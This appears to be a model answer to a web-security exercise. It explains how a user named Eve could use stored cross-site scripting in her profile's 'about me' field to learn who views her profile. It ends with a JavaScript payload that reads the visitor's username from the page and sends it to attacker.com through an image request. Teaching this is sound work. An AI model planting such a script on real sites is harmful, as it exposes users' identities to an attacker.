

### Answer to Question A

**Method:** Stored Cross-Site Scripting (XSS)

**Reasoning:**

Eve can discover the usernames of users visiting her profile by injecting a malicious JavaScript script into her *about me* section. This exploits a Stored XSS vulnerability. The process works as follows:

1.  **Injection**: The problem states that HTML content from the *about me* section is displayed to users who view Eve's profile. Eve can use this feature to embed a `<script>` tag containing malicious code into her profile page.
2.  **Execution Context**: When a logged-in user views Eve's profile, the server sends the profile page to the user's browser. The browser parses and executes the malicious script. Crucially, this script runs in the security context of `friendly.com` with the privileges of the logged-in user.
3.  **Data Extraction**: The problem specifies that the viewer's username is displayed on the page. This implies the username is present in the page's Document Object Model (DOM). The injected script can access the DOM to locate the specific HTML element containing the username (e.g., using `document.getElementById` or similar selectors) and extract the text.
4.  **Exfiltration**: Once the username is obtained in a JavaScript variable, the script can transmit it to a server controlled by Eve. This is typically achieved by creating an `Image` object (e.g., `new Image()`) and setting its `src` attribute to a URL on Eve's server, appending the username as a query parameter (e.g., `http://attacker.com/log?user=...`).
5.  **Observation**: Eve can host a web server that logs incoming requests. By monitoring the access logs of her server, she can see the usernames sent by the visitors, thereby identifying who visited her profile.

**Example Payload:**

Eve can insert the following code into her *about me* section:

```html
<script>
  // Extract the username from the DOM
  // Assuming the username is in an element with id="current_user"
  var visitorName = document.getElementById('current_user').innerText;
  
  // Exfiltrate the name to an attacker-controlled server
  var request = new Image();
  request.src = "http://attacker.com/collect?u=" + encodeURIComponent(visitorName);
</script>
```

When any user visits Eve's profile, their browser executes this script, making a request to `attacker.com` containing the visitor's username. Eve then checks the access logs of `attacker.com` to identify the user.